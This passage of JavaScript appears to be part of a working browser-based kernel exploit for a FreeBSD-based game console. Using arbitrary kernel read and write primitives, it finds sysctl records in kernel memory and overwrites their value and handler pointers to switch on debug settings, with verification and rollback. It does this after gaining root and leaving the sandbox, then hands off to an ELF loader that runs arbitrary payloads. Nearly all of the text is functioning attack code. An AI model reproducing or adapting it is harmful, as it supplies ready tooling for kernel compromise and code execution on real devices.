                {name: "rcmgr_utoken_store_mode", at: 0x2c334e0, namePtr: 0xffffffff814c8b6fn, handler: 0xffffffff804793f8n, desc: 0xffffffff8156f9c2n}];
            /* Approved FreeBSD integer leaves from the dense p1003_1b cluster.
             * Their short names identify records; their full sysctl paths are
             * used for the read-only armed preflight. Any four unanimous live
             * records suffice, while ambiguity or disagreement fails closed. */
            var LEAF_SOURCE_POOL = [
                {name: "asynchronous_io", path: "p1003_1b.asynchronous_io", at: 0x2c22450},
                {name: "message_passing", path: "p1003_1b.message_passing", at: 0x2c22630},
                {name: "prioritized_io", path: "p1003_1b.prioritized_io", at: 0x2c22690},
                {name: "priority_scheduling", path: "p1003_1b.priority_scheduling", at: 0x2c226f0},
                {name: "realtime_signals", path: "p1003_1b.realtime_signals", at: 0x2c22750},
                {name: "semaphores", path: "p1003_1b.semaphores", at: 0x2c227b0},
                {name: "synchronized_io", path: "p1003_1b.synchronized_io", at: 0x2c228d0}];
            /* the leaf as the process itself gets it: the kernel is asked
             * for the leaf's number by its name, then for its value. The
             * small buffers lie in the program's own memory, beyond what the
             * copies through the pipe use (written through the core's own
             * view of it: the root step's helpers of other names are not
             * used here). */
            async function askLeaf(path) {
                var a0 = Number(core.base + LEAF_ASK), at0 = core.at, text = path + String.fromCharCode(0),
                    w, i, value = 0, mibBytes = 0n, mibWords = 0n, mib = [];
                for (i = 0; i < 0x90; i += 1) core.bytes[a0 + i] = 0;
                core.view.setUint32(a0, 0, true);                        /* {0, 3}: a leaf's number by its name */
                core.view.setUint32(a0 + 4, 3, true);
                core.view.setBigUint64(a0 + 8, 0x40n, true);             /* room for the number */
                for (i = 0; i < text.length; i += 1) core.bytes[a0 + 0x10 + i] = text.charCodeAt(i);
                w = await call(SYS_SYSCTL, [at0(LEAF_ASK), 2n, at0(LEAF_ASK + 0x40n), at0(LEAF_ASK + 8n), at0(LEAF_ASK + 0x10n), BigInt(path.length)]);
                if (!w.ok || w.rawReturn !== 0n)
                    return {ok: 0, why: "number-" + (w.ok ? hex64(w.rawReturn) : "errno-" + w.errno)};
                mibBytes = core.view.getBigUint64(a0 + 8, true);
                if (mibBytes === 0n || mibBytes > 0x40n || (mibBytes & 3n) !== 0n)
                    return {ok: 0, why: "number-size-" + hex64(mibBytes)};
                mibWords = mibBytes / 4n;
                for (i = 0; i < Number(mibWords); i += 1)
                    mib.push(core.view.getUint32(a0 + 0x40 + i * 4, true));
                core.view.setBigUint64(a0 + 0x80, 4n, true);             /* room for the value */
                core.view.setUint32(a0 + 0x88, 0, true);
                w = await call(SYS_SYSCTL, [at0(LEAF_ASK + 0x40n), mibWords, at0(LEAF_ASK + 0x88n), at0(LEAF_ASK + 0x80n), 0n, 0n]);
                if (!w.ok || w.rawReturn !== 0n)
                    return {ok: 0, why: "value-" + (w.ok ? hex64(w.rawReturn) : "errno-" + w.errno),
                        mibBytes: Number(mibBytes), mib: Object.freeze(mib.slice())};
                value = core.view.getInt32(a0 + 0x88, true);
                return {ok: 1, value: value, why: null,
                    mibBytes: Number(mibBytes), mib: Object.freeze(mib.slice())};
            }
            /* one 64-bit word of kernel data written, and read back both ways */
            var leafPutError = null;
            async function leafPut(kva, value) {
                var t, got = null;
                for (t = 0; t < 4; t += 1) {
                    try {
                        await kwrite64(kva, value);
                        got = await krd64(kva);
                    } catch (error) {
                        got = null;
                        leafPutError = errText(error);
                    }
                    if (got === value) return true;
                    /* what was read back, when anything was: a write or a
                     * read that failed keeps saying what failed */
                    if (got !== null) leafPutError = "readback-" + hex64(got);
                }
                return false;
            }
            /* The handler word of a target written, and the whole record
             * read back both ways: done when the word is as written (the
             * record as read is what comes back), written again while it is
             * not, as every word is; a write or a read that fails gives no
             * record, and the word is written again as well. The record read
             * here is the one the step is judged by (its two words changed,
             * nothing else), so it is not read once more right after: until
             * here the word alone was read back and the record read again
             * immediately after it, the same bytes copied twice. */
            async function leafHandlerPut(leaf, value) {
                var t, rec2 = null, got = null;
                for (t = 0; t < 4; t += 1) {
                    try {
                        await kwrite64(leaf.liveAt + 0x38n, value);
                        rec2 = await kread2(leaf.liveAt, 0x60);
                        got = u64(rec2, 0x38);
                    } catch (error) {
                        rec2 = null;
                        got = null;
                        leafPutError = errText(error);
                    }
                    if (got === value) return rec2;
                    if (got !== null) leafPutError = "readback-" + hex64(got);
                }
                return null;
            }
            async function debugLeaves() {
                var out = {ok: 0, written: 0, attemptedWrites: 0, confirmed: 0, step: "start", why: null,
                        error: null, rollback: null, leaves: [], sourceSelected: [], sourceAsked: []},
                    kbase = LINK_BASE_1422 + slide, t0 = Date.now(), i, k, ts = [], src, rec, chk, leaf, w1, w2, rec2,
                    changed, asked, rows = 0, entry, handlerKva = 0n, targetList = 0n, bands = {},
                    textCache = {}, textReads = 0, touched = [], pageCache = {}, pageReads = 0,
                    sourceFound = [], selectedSources = [], targetResolved = {}, textPages = {}, recs = [];
                extra.leaves = out;
                async function tell(step, more) {
                    rows += 1;
                    await emit("LEAF", Object.freeze(Object.assign({step: step, n: rows, ms: Date.now() - t0}, more || {})));
                }
                function imagePtr(v) {
                    return v >= kbase && v < kbase + 0x4000000n;
                }
                function imageTextPtr(v) {
                    return v >= kbase && v + 40n <= kbase + 0x4000000n;
                }
                function execPtr(v) {
                    return v >= kbase && v < kbase + LEAF_EXEC_HI && (v & 7n) === 0n;
                }
                function handlerOffset(v) {
                    return imagePtr(v) ? hex64(v - kbase) : null;
                }
                /* Only layout invariants needed to dereference the name and
                 * format are used before the exact live name is known. Source
                 * arguments and handlers are deliberately not prefiltered. */
                function nameFirstShape(r) {
                    return (u32(r, 0x1c) & 0xff) === 2 &&
                        imageTextPtr(u64(r, 0x30)) && imageTextPtr(u64(r, 0x40)) &&
                        u64(r, 0x48) === 0n && imagePtr(u64(r, 0x50));
                }
                function sourceBad(r) {
                    if (u32(r, 0x58) !== 1) return "approved";
                    return execPtr(u64(r, 0x38)) ? null : "handler-exec";
                }
                function targetBad(r) {
                    if (!imagePtr(u64(r, 0x08)) || u64(r, 0x08) === 0n) return "list";
                    if (u64(r, 0x20) !== 0n) return "argument";
                    if (u64(r, 0x28) !== 0n) return "value";
                    if (!execPtr(u64(r, 0x38))) return "handler-exec";
                    if (u32(r, 0x58) !== 1) return "approved";
                    return null;
                }
                /* The complete records of the six targets as they are now,
                 * each read both ways. As with the texts, every read copies
                 * a whole page of the kernel: a target that lies whole in a
                 * page is had with one read of that page (the six lie on two
                 * pages in the kernel of 14.22), and a record that runs over
                 * the end of its page is read by itself, across both. The
                 * bytes compared are the ones the record's own read would
                 * have given, out of the same page. */
                async function readTargets() {
                    var pages = {}, keys = [], out2 = [], i2, at2, whole, page;
                    for (i2 = 0; i2 < LEAVES.length; i2 += 1) {
                        at2 = LEAVES[i2].liveAt;
                        if (Number(at2 & 0xfffn) + 0x60 > 0x1000) continue;
                        page = (at2 & ~0xfffn).toString();
                        if (!Object.prototype.hasOwnProperty.call(pages, page)) { pages[page] = null; keys.push(page); }
                    }
                    for (i2 = 0; i2 < keys.length; i2 += 1) pages[keys[i2]] = await kread2(BigInt(keys[i2]), 0x1000);
                    for (i2 = 0; i2 < LEAVES.length; i2 += 1) {
                        at2 = LEAVES[i2].liveAt;
                        whole = Number(at2 & 0xfffn) + 0x60 <= 0x1000;
                        if (whole)
                            out2.push(pages[(at2 & ~0xfffn).toString()].subarray(Number(at2 & 0xfffn), Number(at2 & 0xfffn) + 0x60));
                        else out2.push(await kread2(at2, 0x60));
                    }
                    return out2;
                }
                async function readRange(group, step, radius, clusterName) {
                    var start = kbase + group.lo, end = kbase + group.hi,
                        bytes2 = new Uint8Array(Number(end - start)), at2, page, pages = 0, added = 0, key;
                    for (at2 = start; at2 < end; at2 += 0x1000n) {
                        key = at2.toString();
                        if (Object.prototype.hasOwnProperty.call(pageCache, key)) page = pageCache[key];
                        else {
                            page = await kread2(at2, 0x1000);
                            pageCache[key] = page;
                            pageReads += 1;
                            added += 1;
                        }
                        bytes2.set(page, Number(at2 - start));
                        pages += 1;
                    }
                    await tell(step, {group: group.name, cluster: clusterName || group.name,
                        radiusHex: radius === null ? null : hex64(radius),
                        startHex: hex64(start), endHex: hex64(end), pages: pages,
                        addedPages: added, cachedPages: pageReads});
                    return Object.freeze({start: start, end: end, bytes: bytes2,
                        origin: step === "scan" ? "primary" : "fallback-" + hex64(radius)});
                }
                async function readFallback(group, radius) {
                    return readRange(Object.freeze({name: group.name + "-fallback",
                        lo: group.center - radius, hi: group.center + radius}),
                        "fallback-scan", radius, group.name);
                }
                /* A structural candidate's name and format are read at most
                 * once. Forty bytes cover every name used here; an unterminated
                 * or non-printable string is not a match. */
                async function cachedText(kva2) {
                    var key = kva2.toString(), b2, s = "", j, value = null;
                    if (Object.prototype.hasOwnProperty.call(textCache, key)) return textCache[key];
                    b2 = await textBytes(kva2);
                    textReads += 1;
                    for (j = 0; j < b2.length; j += 1) {
                        if (b2[j] === 0) { value = s; break; }
                        if (b2[j] < 32 || b2[j] >= 127) break;
                        s += String.fromCharCode(b2[j]);
                    }
                    textCache[key] = value;
                    return value;
                }
                /* The forty bytes at a kernel address. Every read copies a
                 * whole page of the kernel whatever is asked of it (both
                 * ways, and the bytes wanted are cut out of the copy), so
                 * in a run that is armed to change the leaves a text is cut
                 * out of a page read once and kept: a second name on the
                 * same page costs no read (in the kernel of 14.22 the
                 * eighty-three texts of the two clusters, as many as the
                 * console of 14.23 reads, lie on fifty-two pages). The bytes
                 * are those the forty-byte read would have given, read from
                 * the same page. A text that would run over the end of its
                 * page is read as it always was, across both pages.
                 * In a run that only discovers nothing changes: every text
                 * is read by itself, forty bytes at a time, as before. */
                async function textBytes(kva2) {
                    var pageKva = kva2 & ~0xfffn, inside = Number(kva2 & 0xfffn), pkey, page;
                    if (LEAF_DISCOVERY_ONLY || inside + 40 > 0x1000) return await kread2(kva2, 40);
                    pkey = pageKva.toString();
                    if (Object.prototype.hasOwnProperty.call(textPages, pkey)) page = textPages[pkey];
                    else {
                        page = await kread2(pageKva, 0x1000);
                        textPages[pkey] = page;
                    }
                    return page.subarray(inside, inside + 40);
                }
                async function scanNamed(group, band, specs, role, matches, seen) {
                    var wanted = {}, off, view, exact, kva2, key, name, format, bad, match, h, spec, s;
                    for (s = 0; s < specs.length; s += 1) wanted[specs[s].name] = specs[s];
                    for (off = 0; off + 0x60 <= band.bytes.length; off += 8) {
                        view = band.bytes.subarray(off, off + 0x60);
                        if (!nameFirstShape(view)) continue;
                        name = await cachedText(u64(view, 0x30));
                        if (name === null || !Object.prototype.hasOwnProperty.call(wanted, name)) continue;
                        format = await cachedText(u64(view, 0x40));
                        kva2 = band.start + BigInt(off);
                        exact = await kread2(kva2, 0x60);
                        if (!sameBytes(view, exact)) throw new Error("leaf-discover-changed-" + name);
                        key = kva2.toString();
                        if (Object.prototype.hasOwnProperty.call(seen, key)) {
                            if (!sameBytes(seen[key].rec, exact)) throw new Error("leaf-discover-rescan-changed-" + name);
                            continue;
                        }
                        bad = format === "I" ? (role === "source" ? sourceBad(exact) : targetBad(exact)) : "format";
                        h = u64(exact, 0x38);
                        spec = wanted[name];
                        match = Object.freeze({at: kva2, rec: exact, bad: bad,
                            as1422: kva2 === kbase + BigInt(spec.at) ? 1 : 0});
                        seen[key] = match;
                        matches[name].push(match);
                        await tell("match", {group: group.name, origin: band.origin, role: role, name: name,
                            atHex: hex64(kva2), type: u32(exact, 0x1c) & 0xffff,
                            listHex: hex64(u64(exact, 0x08)), arg1Hex: hex64(u64(exact, 0x20)),
                            valueHex: hex64(u64(exact, 0x28)), handlerHex: hex64(h),
                            handlerOffsetHex: handlerOffset(h), approved: u32(exact, 0x58),
                            format: format, valid: bad === null ? 1 : 0, why: bad});
                    }
                }
                function missingOrThrow(specs, role, matches) {
                    var missing = [], s, name, found;
                    for (s = 0; s < specs.length; s += 1) {
                        name = specs[s].name;
                        found = matches[name];
                        if (found.length > 1) throw new Error("leaf-ambiguous-" + name + "-" + found.length);
                        if (found.length === 1 && found[0].bad !== null)
                            throw new Error("leaf-" + role + "-" + name + "-" + found[0].bad);
                        if (found.length === 0) missing.push(name);
                    }
                    return missing;
                }
                async function resolveGroup(group, primaryBand, specs, role) {
                    var matches = {}, seen = {}, missing, radius = null, band = primaryBand,
                        r, s, name, found, result = {};
                    for (s = 0; s < specs.length; s += 1) matches[specs[s].name] = [];
                    await scanNamed(group, band, specs, role, matches, seen);
                    missing = missingOrThrow(specs, role, matches);
                    for (r = 0; missing.length !== 0 && r < LEAF_FALLBACK_RADII.length; r += 1) {
                        radius = LEAF_FALLBACK_RADII[r];
                        band = await readFallback(group, radius);
                        await scanNamed(group, band, specs, role, matches, seen);
                        missing = missingOrThrow(specs, role, matches);
                    }
                    for (s = 0; s < specs.length; s += 1) {
                        name = specs[s].name;
                        found = matches[name];
                        await tell("discover", {group: group.name, role: role, name: name,
                            candidates: found.length,
                            addresses: Object.freeze(found.slice(0, 4).map(function (one) { return hex64(one.at); })),
                            fallbackRadiusHex: radius === null ? null : hex64(radius)});
                    }
                    if (missing.length !== 0) throw new Error("leaf-discover-" + missing[0] + "-0");
                    for (s = 0; s < specs.length; s += 1) result[specs[s].name] = matches[specs[s].name][0];
                    return result;
                }
                function sourcePoolState(specs, matches) {
                    var found = [], handler = 0n, s, name, rows2, one, h;
                    for (s = 0; s < specs.length; s += 1) {
                        name = specs[s].name;
                        rows2 = matches[name];
                        if (rows2.length > 1) throw new Error("leaf-ambiguous-" + name + "-" + rows2.length);
                        if (rows2.length === 1 && rows2[0].bad !== null)
                            throw new Error("leaf-source-" + name + "-" + rows2[0].bad);
                        if (rows2.length === 1) {
                            one = rows2[0];
                            h = u64(one.rec, 0x38);
                            if (handler === 0n) handler = h;
                            else if (handler !== h) throw new Error("handler-not-one");
                            found.push(Object.freeze({spec: specs[s], match: one}));
                        }
                    }
                    return found;
                }
                async function resolveSourcePool(group, primaryBand, specs) {
                    var matches = {}, seen = {}, found, radius = null, band = primaryBand,
                        r, s, name, rows2;
                    for (s = 0; s < specs.length; s += 1) matches[specs[s].name] = [];
                    await scanNamed(group, band, specs, "source", matches, seen);
                    found = sourcePoolState(specs, matches);
                    for (r = 0; found.length < 4 && r < LEAF_FALLBACK_RADII.length; r += 1) {
                        radius = LEAF_FALLBACK_RADII[r];
                        band = await readFallback(group, radius);
                        await scanNamed(group, band, specs, "source", matches, seen);
                        found = sourcePoolState(specs, matches);
                    }
                    for (s = 0; s < specs.length; s += 1) {
                        name = specs[s].name;
                        rows2 = matches[name];
                        await tell("discover", {group: group.name, role: "source", name: name,
                            path: specs[s].path, candidates: rows2.length,
                            addresses: Object.freeze(rows2.slice(0, 4).map(function (one) { return hex64(one.at); })),
                            fallbackRadiusHex: radius === null ? null : hex64(radius)});
                    }
                    if (found.length < 4) throw new Error("leaf-source-pool-few-" + found.length);
                    return found;
                }
                async function rollbackTouched(reason) {
                    var rb = {needed: 1, reason: reason, targets: touched.length, attempted: 0, restored: 0,
                            errors: 0, failures: []}, n, item, okHandler, okValue, full, back, why;
                    for (n = touched.length - 1; n >= 0; n -= 1) {
                        item = touched[n];
                        okHandler = false;
                        okValue = false;
                        full = false;
                        why = null;
                        try {
                            leafPutError = null;
                            rb.attempted += 1;
                            okHandler = await leafPut(item.liveAt + 0x38n, item.originalHandler);
                            if (!okHandler) why = "handler-" + leafPutError;
                            leafPutError = null;
                            rb.attempted += 1;
                            okValue = await leafPut(item.liveAt + 0x28n, item.originalValue);
                            if (!okValue) why = (why ? why + ";" : "") + "value-" + leafPutError;
                            back = await kread2(item.liveAt, 0x60);
                            full = sameBytes(back, item.rec);
                            if (!full) why = (why ? why + ";" : "") + "record";
                        } catch (error) {
                            why = (why ? why + ";" : "") + errText(error);
                        }
                        if (okHandler && okValue && full) rb.restored += 1;
                        else {
                            rb.errors += 1;
                            rb.failures.push(Object.freeze({name: item.name, handler: okHandler ? 1 : 0,
                                value: okValue ? 1 : 0, full: full ? 1 : 0,
                                error: String(why || "unknown").slice(0, 120)}));
                        }
                    }
                    rb.failures = Object.freeze(rb.failures.slice(0, 6));
                    out.rollback = Object.freeze(rb);
                    if (rb.errors === 0) out.written = 0;
                    out.ok = 0;
                    out.confirmed = 0;
                    await tell("rollback", {reason: rb.reason, targets: rb.targets, attempted: rb.attempted,
                        restored: rb.restored, errors: rb.errors, failures: rb.failures});
                    return out.rollback;
                }
                try {
                    /* 1. Read the two small primary clusters once. Their page
                     * cache is reused by progressively wider bounded shells. */
                    out.step = "scan";
                    bands.coreSources = await readRange(LEAF_SCAN_GROUPS.coreSources, "scan", null, null);
                    bands.clusterB = await readRange(LEAF_SCAN_GROUPS.clusterB, "scan", null, null);
                    /* 2. Locate at least four independently named core sources
                     * of the kernel's live plain-integer handler. Every source
                     * found in the bounded scan must agree; the first four in
                     * the fixed pool order become the armed preflight quorum. */
                    out.step = "sources";
                    sourceFound = await resolveSourcePool(LEAF_SCAN_GROUPS.coreSources,
                        bands.coreSources, LEAF_SOURCE_POOL);
                    selectedSources = sourceFound.slice(0, 4);
                    for (i = 0; i < sourceFound.length; i += 1)
                        ts.push(u64(sourceFound[i].match.rec, 0x38));
                    handlerKva = ts[0];
                    if (!execPtr(handlerKva)) {
                        out.why = "handler-range-" + hex64(handlerKva);
                        return out;
                    }
                    out.handlerHex = hex64(handlerKva);
                    out.handlerOffsetHex = hex64(handlerKva - kbase);
                    for (i = 0; i < selectedSources.length; i += 1) {
                        src = selectedSources[i];
                        entry = Object.freeze({name: src.spec.name, path: src.spec.path,
                            atHex: hex64(src.match.at), handlerHex: out.handlerHex,
                            handlerOffsetHex: out.handlerOffsetHex});
                        out.sourceSelected.push(entry);
                        await tell("source-selected", entry);
                    }
                    await tell("handler-live", {values: Object.freeze(ts.map(hex64)),
                        handlerHex: out.handlerHex, offsetHex: out.handlerOffsetHex,
                        found: sourceFound.length, selected: selectedSources.length, unanimous: 1});
                    /* 3. Locate the six target leaves by their live names.
                     * Only the targets must share one nonzero list pointer. */
                    out.step = "targets";
                    targetResolved = await resolveGroup(LEAF_SCAN_GROUPS.clusterB, bands.clusterB, LEAVES, "target");
                    for (i = 0; i < LEAVES.length; i += 1) {
                        leaf = LEAVES[i];
                        chk = targetResolved[leaf.name];
                        rec = chk.rec;
                        leaf.liveAt = chk.at;
                        leaf.rec = rec;
                        leaf.bad = null;
                        k = u64(rec, 0x08);
                        if (targetList === 0n) targetList = k;
                        else if (targetList !== k) throw new Error("leaf-target-list-" + leaf.name);
                        entry = Object.freeze({name: leaf.name, atHex: hex64(leaf.liveAt), may: 1,
                            why: null, as1422: leaf.liveAt === kbase + BigInt(leaf.at) ? 1 : 0,
                            listHex: hex64(k), handlerHex: hex64(u64(rec, 0x38)), valueHex: hex64(u64(rec, 0x28))});
                        out.leaves.push(entry);
                        await tell("target", entry);
                    }
                    if (targetList === 0n) throw new Error("leaf-target-list-zero");
                    out.targetListHex = hex64(targetList);
                    out.discoveryOnly = LEAF_DISCOVERY_ONLY ? 1 : 0;
                    await tell("discovery-done", {sources: selectedSources.length,
                        sourceFound: sourceFound.length, sourcePool: LEAF_SOURCE_POOL.length, targets: LEAVES.length,
                        unique: 1, handlerHex: out.handlerHex, handlerOffsetHex: out.handlerOffsetHex,
                        listHex: out.targetListHex, textReads: textReads,
                        enableRequested: LEAF_ENABLE_REQUESTED ? 1 : 0, writes: 0, queries: 0});
                    if (LEAF_DISCOVERY_ONLY) {
                        out.step = "discovery-done";
                        out.why = "discovery-only";
                        return out;
                    }
                    /* The selected four core sources are queried by full path
                     * while their original records are still intact. All four
                     * must resolve and answer before the first target mutation. */
                    out.step = "source-preflight";
                    for (i = 0; i < selectedSources.length; i += 1) {
                        src = selectedSources[i].spec;
                        asked = await askLeaf(src.path);
                        entry = Object.freeze({name: src.name, path: src.path, ok: asked.ok,
                            value: asked.value, why: asked.why, mibBytes: asked.mibBytes,
                            mib: asked.mib || Object.freeze([])});
                        out.sourceAsked.push(entry);
                        await tell("source-preflight", entry);
                        if (asked.ok !== 1) {
                            out.why = "source-preflight-" + src.name + "-" + String(asked.why || "failed");
                            return out;
                        }
                    }
                    out.sourcePreflight = 1;
                    try {
                        /* Reread all six complete records immediately before
                         * the first mutation and retain the original words. */
                        out.step = "prewrite";
                        recs = await readTargets();
                        for (i = 0; i < LEAVES.length; i += 1) {
                            leaf = LEAVES[i];
                            rec2 = recs[i];
                            if (!sameBytes(rec2, leaf.rec))
                                throw new Error("prewrite-changed-" + leaf.name);
                            leaf.prewriteRec = rec2;
                            leaf.originalValue = u64(rec2, 0x28);
                            leaf.originalHandler = u64(rec2, 0x38);
                        }
                        out.prewriteExact = 1;

                        /* A target is touched before its first write: a failed
                         * primitive may still have changed kernel memory. */
                        out.step = "write";
                        for (i = 0; i < LEAVES.length; i += 1) {
                            leaf = LEAVES[i];
                            rec2 = await kread2(leaf.liveAt, 0x60);
                            if (!sameBytes(rec2, leaf.prewriteRec))
                                throw new Error("before-leaf-changed-" + leaf.name);
                            touched.push(leaf);
                            leafPutError = null;
                            out.attemptedWrites += 1;
                            w1 = await leafPut(leaf.liveAt + 0x28n, 1n);
                            if (w1) out.written += 1;
                            if (!w1) {
                                await tell("write", {name: leaf.name, field: "value", ok: 0, error: leafPutError});
                                throw new Error("write-" + leaf.name + "-value-" + leafPutError);
                            }
                            leafPutError = null;
                            out.attemptedWrites += 1;
                            w2 = await leafHandlerPut(leaf, handlerKva);
                            if (w2) out.written += 1;
                            if (!w2) {
                                await tell("write", {name: leaf.name, field: "value", ok: 1, error: null});
                                await tell("write", {name: leaf.name, field: "handler", ok: 0, error: leafPutError});
                                throw new Error("write-" + leaf.name + "-handler-" + leafPutError);
                            }
                            /* With no awaited telemetry between the last write
                             * and the record read in its read-back, validate
                             * this target before moving on to another record. */
                            rec2 = w2;
                            changed = [];
                            for (k = 0; k < 0x60; k += 8)
                                if (u64(rec2, k) !== u64(leaf.rec, k)) changed.push(k);
                            leaf.again = Object.freeze({name: leaf.name, changed: changed,
                                valueHex: hex64(u64(rec2, 0x28)), handlerHex: hex64(u64(rec2, 0x38))});
                            await tell("write", {name: leaf.name, field: "value", ok: 1, error: null});
                            await tell("write", {name: leaf.name, field: "handler", ok: 1, error: null});
                            await tell("again", leaf.again);
                            if (changed.length !== 2 || changed[0] !== 0x28 || changed[1] !== 0x38 ||
                                    u64(rec2, 0x28) !== 1n || u64(rec2, 0x38) !== handlerKva)
                                throw new Error("again-" + leaf.name + "-changed-" + changed.join(","));
                            leaf.done = 1;
                        }

                        /* A silent final audit catches later drift without
                         * duplicating the per-leaf `again` telemetry rows. */
                        out.step = "final-audit";
                        recs = await readTargets();
                        for (i = 0; i < LEAVES.length; i += 1) {
                            leaf = LEAVES[i];
                            rec2 = recs[i];
                            changed = [];
                            for (k = 0; k < 0x60; k += 8)
                                if (u64(rec2, k) !== u64(leaf.rec, k)) changed.push(k);
                            if (changed.length !== 2 || changed[0] !== 0x28 || changed[1] !== 0x38 ||
                                    u64(rec2, 0x28) !== 1n || u64(rec2, 0x38) !== handlerKva)
                                throw new Error("audit-" + leaf.name + "-changed-" + changed.join(","));
                        }
                        out.auditExact = 1;

                        /* All six sysctl queries must return exactly one. */
                        out.step = "ask-after";
                        out.asked = [];
                        for (i = 0; i < LEAVES.length; i += 1) {
                            leaf = LEAVES[i];
                            asked = await askLeaf("machdep." + leaf.name);
                            entry = Object.freeze({name: leaf.name, ok: asked.ok, value: asked.value,
                                why: asked.why, mibBytes: asked.mibBytes,
                                mib: asked.mib || Object.freeze([])});
                            out.asked.push(entry);
                            await tell("ask-after", entry);
                            if (asked.ok !== 1 || asked.value !== 1)
                                throw new Error("ask-" + leaf.name + "-" + String(asked.why || asked.value));
                        }
                        /* For the log: the number the kernel gave for each
                         * name next to the number in the record that was
                         * changed. At +0x18 of a leaf's record is the number
                         * it is asked by (in the kernel of 14.22 the number is
                         * set there when a leaf is added, and given back when
                         * a leaf is asked for by its name), so two different
                         * numbers would mean the name led to another record.
                         * Both are in hand: one from the questions just made,
                         * the other from the record read at discovery.
                         * Nothing is decided by them: the console's own runs
                         * are to show whether the two agree there before a
                         * leaf is refused for their sake. */
                        out.numbers = Object.freeze(LEAVES.map(function (one, i2) {
                            var mib2 = out.asked[i2].mib, n2 = mib2.length ? mib2[mib2.length - 1] : null;
                            return Object.freeze({name: one.name, recordHex: hexN(one.rec, 0x18, 4),
                                askedHex: n2 === null ? null : hexN([n2 & 255, (n2 >> 8) & 255, (n2 >> 16) & 255, (n2 >>> 24) & 255], 0, 4)});
                        }));
                        out.rollback = Object.freeze({needed: 0, attempted: 0, restored: 0,
                            errors: 0, reason: null, failures: Object.freeze([])});
                        out.ok = 1;
                        out.confirmed = 1;
                        out.why = null;
                        out.step = "done";
                    } catch (mutationError) {
                        out.why = errText(mutationError);
                        out.step = "rollback";
                        var rollbackResult = await rollbackTouched(out.why);
                        out.step = rollbackResult.errors === 0 ? "rolled-back" : "rollback-failed";
                        return out;
                    }
                } catch (error) {
                    out.why = errText(error);
                } finally {
                    out.ms = Date.now() - t0;
                    out.leaves = Object.freeze(out.leaves);
                    out.sourceSelected = Object.freeze(out.sourceSelected || []);
                    out.sourceAsked = Object.freeze(out.sourceAsked || []);
                    out.asked = Object.freeze(out.asked || []);
                }
                return out;
            }
            /* The block is looked at in the root step, and the leaves are
             * changed here, only in a run that is whole so far (the repair
             * complete, root, out of the sandbox): in a run that is not, the
             * page is not safe to close and the owner restarts the console,
             * which would undo it anyway. Whatever comes of it, the run goes
             * on (to its close). */
            /* options.leafDiscovery === false: the step is off (the page asks for
             * that when its switch is not armed): nothing is looked for */
            if (options.leafDiscovery !== false && extra.debug && extra.debug.sane === 1 &&
                    rt.ok === 1 && rt.out === 1 &&
                    rep.errors === 0 && rep.left === 0 && rep.extra === 0) {
                try {
                    extra.leaves = await debugLeaves();
                    if (extra.leaves.ok === 1) {
                        extra.debug = Object.freeze(Object.assign({}, extra.debug, {ok: 1, written: extra.leaves.written, way: "leaves",
                            confirmed: extra.leaves.confirmed, asked: extra.leaves.asked, error: null}));
                        await emit("DEBUG", extra.debug);
                    } else extra.debug = Object.freeze(Object.assign({}, extra.debug, {why: extra.leaves.why}));
                } catch (error) {
                    extra.leaves = Object.freeze({ok: 0, written: 0, why: errText(error)});
                    extra.debug = Object.freeze(Object.assign({}, extra.debug, {why: errText(error)}));
                }
            } else extra.leaves = Object.freeze({ok: 0, written: 0,
                why: options.leafDiscovery === false ? "off" : "not-a-whole-run"});

            /* ---- official ELF loader handoff ----
             * This is separately armed by the server. First execute a
             * harmless SDK payload and require its exact return marker; then
             * execute the upstream three-stage elfldr. The browser payload
             * returns after it has injected Redis, which spawns the independent
             * elfldr process. Neither browser payload writes the protected
             * QA/security block on the guarded 14.23 build. */
            if (options.elfldr === true) {
                var elfState = {armed: 1, ready: 0}, elfLive = null;
                var handoffMayBeActive = false;
                try {
                    if (rt.ok !== 1 || rt.out !== 1 || rep.errors !== 0 ||
                            rep.left !== 0 || rep.extra !== 0)
                        throw new Error("elfldr-not-a-whole-rooted-run");
                    if (!root.WK1423ElfLoader ||
                            typeof root.WK1423ElfLoader.run !== "function")
                        throw new Error("elfldr-launcher-module-missing");
                    if (!(options.elfldrSmokeBytes instanceof Uint8Array) ||
                            !(options.elfldrBytes instanceof Uint8Array))
                        throw new Error("elfldr-payload-bytes-missing");

                    elfLive = await makeElfldrHandoff();
                    elfState.bridge = elfLive.public;
                    await emit("ELFLDR-ABI", elfLive.public);
                    /* Raw thr_create inherits its caller's TCB base on
                     * 14.23.  Run the pthread entry points on the real
                     * browser owner thread through the retained dispatch;
                     * the raw worker remains only the map/copy controller. */
                    var launchWorker = proven.workerHandle;
                    if (!launchWorker ||
                            typeof launchWorker.invokeOwnerStub !== "function")
                        throw new Error("elfldr-pthread-launcher-missing");
                    elfState.launcher = Object.freeze({ok: 1,
                        controlTidHex: proven.tidHex,
                        mode: "owner-thread-pthread", uniqueTls: 1});
                    await emit("ELFLDR-LAUNCHER", elfState.launcher);
                    var contextAt = Number(base + BigInt(OFF.ctx));
                    /* The loader uses the synchronous trio only while no
                     * payload thread exists (mapping, copying, and the
                     * cleanup after the join); launch, polling and join stay
                     * on the polled trio.  `call` answers synchronously only
                     * where the transport proved it, polled otherwise.  The
                     * trio is handed over only when the page says so
                     * (window.WK1423ElfldrFast): without it the loader goes the
                     * polled way throughout, as on the console so far. */
                    var elfFast = root.WK1423ElfldrFast === true;
                    var elfEnv = {call: callPolled, writeUser: writeUserPolled,
                        readUser: readUserPolled, sleep: sleep, UC: UC,
                        callSync: elfFast ? call : undefined, writeUserSync: elfFast ? writeUser : undefined,
                        readUserSync: elfFast ? readUser : undefined,
                        contextBytes: new Uint8Array(bytes.slice(contextAt,
                            contextAt + UC.SIZE)),
                        syscallSeed: elfLive.syscallPointer,
                        thrExitWrapper: libkernel + 0x1b6d0n,
                        rwpipe: [elfLive.pipeR, elfLive.pipeW],
                        rwpair: [elfLive.master, elfLive.victim],
                        kpipeAddr: elfLive.kpipeAddr,
                        kdataBase: elfLive.kdataBase,
                        /* Keep each single-worker pipe transfer below the
                         * pipe's guaranteed writable capacity.  A 0x4000
                         * write can wait for a reader that this same worker
                         * cannot issue until the write returns. */
                        copyChunk: 0x1000, pollMs: 50, cleanup: true,
                        pthreadCreateAddress: libkernel + 0x21360n,
                        pthreadJoinAddress: libkernel + 0x22b20n,
                        callOwner: function (target) {
                            return launchWorker.invokeOwnerStub(target);
                        }};

                    handoffMayBeActive = true;
                    var smoke = await root.WK1423ElfLoader.run(
                        options.elfldrSmokeBytes, elfEnv, {timeoutMs: 60000});
                    handoffMayBeActive = smoke.threadExited !== 1;
